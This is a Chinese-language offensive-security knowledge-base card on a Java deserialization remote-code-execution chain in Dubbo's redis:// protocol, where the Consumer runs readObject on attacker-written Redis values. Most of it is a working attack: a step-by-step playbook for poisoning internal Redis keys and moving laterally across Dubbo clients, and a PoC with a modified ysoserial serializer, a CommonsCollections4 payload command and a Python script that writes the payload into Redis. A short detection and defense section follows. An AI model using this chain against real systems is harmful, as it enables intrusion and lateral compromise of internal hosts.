---
id: web-java-deser-dubbo-redis-protocol-get-readobject-consumer-rce
title: Dubbo Redis 协议 RedisProtocol.get 把 Redis key 值当 Java 原生序列化流 readObject：控制 Consumer 引用的内网 Redis 后横向 RCE
type: scenario
domain: web
path: web/java/deserialization
technique: dubbo-redis-protocol-get-java-deserialization-consumer-rce
tags:
- java
- dubbo
- deserialization
- rce
- redis
- rpc
- lateral-movement
- ysoserial
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V956
  verified_at: '2026-11-18T06:29:58+08:00'
  notes: 已对照原文与全部27图（01-20、22-28，源缺21）核对：图07 RedisProtocol.doInvoke 的 get 分支 jedis.get 后 getSerialization().deserialize+oin.readObject、图08 JavaObjectInput、图09 JavaObjectInput.readObject 的 readByte 校验、图10 计算器、图17/20 附件与 Redis key 可控。原文『在字节码前先放一个字节的0数据』为笔误（b==0 会 return null），卡按实际改造 writeByte(1)（非零字节）表述正确；版本按原文仅环境 Dubbo 2.7.8 未给区间，已 clear。dedup：仅自身 exact，与 HTTP/registry hijack/Shiro redis 等非同一条链，dedup_review 成立；dup-scan 无本篇 pair。未验证点：未本机复跑。
url: /docs/web/java/deserialization/web-java-deser-dubbo-redis-protocol-get-readobject-consumer-rce/
draft: false
kb_aliases:
- Dubbo Redis 协议反序列化
- RedisProtocol doInvoke readObject
- Dubbo redis get getshell
- JavaObjectInput readByte 绕过
- ysoserial writeByte(1)
- Dubbo client 横向
---

## 一句话结论

Dubbo 的 `redis://` 协议在 Consumer 侧处理 `get` 方法时，会把远端 Redis 中 key 的字节值直接交给 `JavaObjectInput.readObject()` 做 Java 原生反序列化；攻击者只要控制（或能写入）Consumer 所引用的内网 Redis，用 ysoserial 生成的序列化 gadget 写入任意 key，Consumer 业务代码执行 `get(key)` 时就会在其进程内触发反序列化 RCE。由于 Dubbo 只提供 redis 协议的服务引用、不导出该协议服务，这条链主要用于拿下内网一台 Redis 后横向批量获取 Dubbo client 主机权限。

## 原理

- **协议入口**：Dubbo 支持 dubbo/rest/http/hessian/redis/memcached/thrift/rmi 等多种协议，协议由服务 URL 前缀决定。Consumer 以 `redis://<host>:<port>/<interface>` 形式引用服务时，调用被路由到 `org.apache.dubbo.rpc.protocol.redis.RedisProtocol`。
- **get 分支直接反序列化**：`RedisProtocol.doInvoke` 中 `if (get.equals(invocation.getMethodName()))` 时，取唯一参数作为 key，`byte[] value = jedis.get(key)`；value 非空则 `ObjectInput oin = getSerialization(url).deserialize(url, new ByteArrayInputStream(value)); return ...(oin.readObject(), invocation)`。案例断点显示实际实现类是 `JavaObjectInput`——它只是 `java.io.ObjectInputStream` 的简单封装，`readObject()` 直接调用原生 `readObject`，对类名/字段没有任何白名单或过滤器。
- **为什么攻击者能控制被反序列化的数据**：反序列化的字节来自 Redis 服务器中的 key 值。攻击者控制 Redis（未授权访问、弱口令、SSRF/配置写入等）后，即可把任意字节写入 key；Consumer 端 `get` 的返回路径把这些字节当成对象流解析。
- **readByte 校验与绕法**：`JavaObjectInput.readObject()` 先 `byte b = getObjectInputStream().readByte(); if (b == 0) return null;` 再 `readObject()`。ysoserial 默认流以 `AC ED` 开头，首字节 0xAC 非零，但原文发现需要在恶意对象字节码之前额外放一个非零字节以稳定走通该校验，故改造 ysoserial 的 `serialize()`：`new ObjectOutputStream(out)` 后先 `objOut.writeByte(1)`，再 `objOut.writeObject(obj)`。
- **攻击面方向**：Dubbo 官方不提供 redis 协议服务的导出（Provider 不会以 redis 协议发布），只提供引用能力，所以入站者不是 Provider 而是 Consumer（client）。真实攻击面是内网横向：先控制一台被 Dubbo Consumer 连接/引用的 Redis，再借业务调用在 client 主机上执行代码。
- **版本说明**：原文以 Dubbo 2.7.8 为最新版本搭建 Demo 并验证，未标注 CVE 与具体修复版本；任何仍按此方式对 Redis 值做 Java 原生反序列化的 Dubbo 版本都具备同类风险。

## 触发条件

- 目标 Dubbo Consumer 使用 `redis://` 协议引用服务，并会调用接口的 `get` 方法。
- 攻击者能控制该 Redis 或能向其写入任意 key（网络可达 + 未授权/弱口令/SSRF）。
- Consumer classpath 存在可用的 Java 原生反序列化 gadget（原文用 CommonsCollections 4，需与目标 JDK 版本匹配）。
- 该 URL 的 serialization 解析为 java 原生序列化（案例断点即 `JavaObjectInput`），且 Consumer 未部署反序列化过滤器/RASP。

## 利用步骤

1. 信息收集：在目标内网确认哪些主机是 Dubbo Consumer、其引用的服务 URL 是否使用 `redis://`，定位对应 Redis 地址（配置、注册中心、流量、端口扫描）。
2. 获取 Redis 写权限（未授权/弱口令/已控跳板），确认可向任意 key 写入二进制值。
3. 改造 ysoserial：在 `serialize(Object, OutputStream)` 中于 `new ObjectOutputStream(out)` 之后加入 `objOut.writeByte(1);`。
4. 生成 payload：`java -jar ysoserial.jar CommonsCollections4 "<command>"`。
5. 把 payload 写入 Redis key（如 `rebeyond`）。
6. 等待或诱导 Consumer 业务调用 `demoService.get("rebeyond")`；Consumer 从 Redis 取回字节并 `readObject`，命令执行。
7. 横向复用：对多个被不同 Consumer 引用的 Redis 批量写入同一 payload，覆盖所有会在下次调用时取该 key 的 Dubbo client。

## PoC

改造 ysoserial（原文片段）：

```java
public static void serialize(final Object obj, final OutputStream out) throws IOException {
    final ObjectOutputStream objOut = new ObjectOutputStream(out);
    objOut.writeByte(1);  // 让 RedisProtocol 的 readByte 校验走后续反序列化
    objOut.writeObject(obj);
}
```

生成并写入 Redis：

```bash
java -jar ysoserial.jar CommonsCollections4 "open /System/Applications/Calculator.app"
```

```python
# 原文脚本：把 payload 文件写入 Redis 的 key
import redis, binascii
r = redis.StrictRedis(host='192.168.176.2', port=6379, db=0)
payload = open('/tmp/payload', 'rb').read()
print(binascii.b2a_hex(payload))
r.set('rebeyond', payload)
```

Consumer 端触发（业务调用，原文 Demo）：

```java
String result = demoService.get("rebeyond");  // 走到 RedisProtocol 的 get 分支并 readObject
```

## 变体与关联

- 关联：[[web-java-deser-dubbo-http-httpinvoker-java-serialized-rce]]（HTTP 协议直接反序列化，CVE-2019-17564）、[[web-java-deser-dubbo-registry-hijack-rogue-provider-consumer-rce]]（注册中心被控后伪造 Provider 响应打 Consumer，同属 Consumer 侧反序列化面）、[[web-java-deser-dubbo-callback-attachment-tostring-provider-rce]]（同版本另一条 Provider 侧分支）。
- 对比：memcached 协议分支未对 key 值做反序列化（原文对比点），因此同类利用只对 redis 协议成立。
- 变体：任何能写入 Redis 原语的通道（未授权 Redis、SSRF/gopher 写 KEY、被攻陷的缓存主机）都可作为投毒入口；gadget 可换成目标 classpath 中可用的其他 Java 原生链。
- 边界：Consumer 不使用 redis 协议、serialization 非 java、Redis 不可写、JDK 对反序列化 gadget 有版本限制（如 JDK 8u191+ 的 JNDI 限制影响部分 JNDI 链）或部署了反序列化过滤器时链失效。

## 检测与防御

- 检测：Dubbo Consumer 日志/流量中出现对 Redis 的 `GET` 且取回值由客户端 `readObject`；Redis 中出现以 `AC ED`（Java 序列化魔数）开头的值；Consumer 进程异常 JNDI/LDAP、命令执行、类加载行为。
- 防御：不要在 Dubbo Consumer 中使用 redis 协议引用不可信 Redis；升级到不再对该值做 Java 原生反序列化的 Dubbo 版本；Redis 加认证/ACL 并网络隔离，禁止业务网段外访问；Consumer 侧部署 Java 反序列化白名单（如 Dubbo 的 SerializeSecurityManager、JEP 290 filter）；从 classpath 移除 CommonsCollections 等危险 gadget；监控注册中心中异常协议 URL。
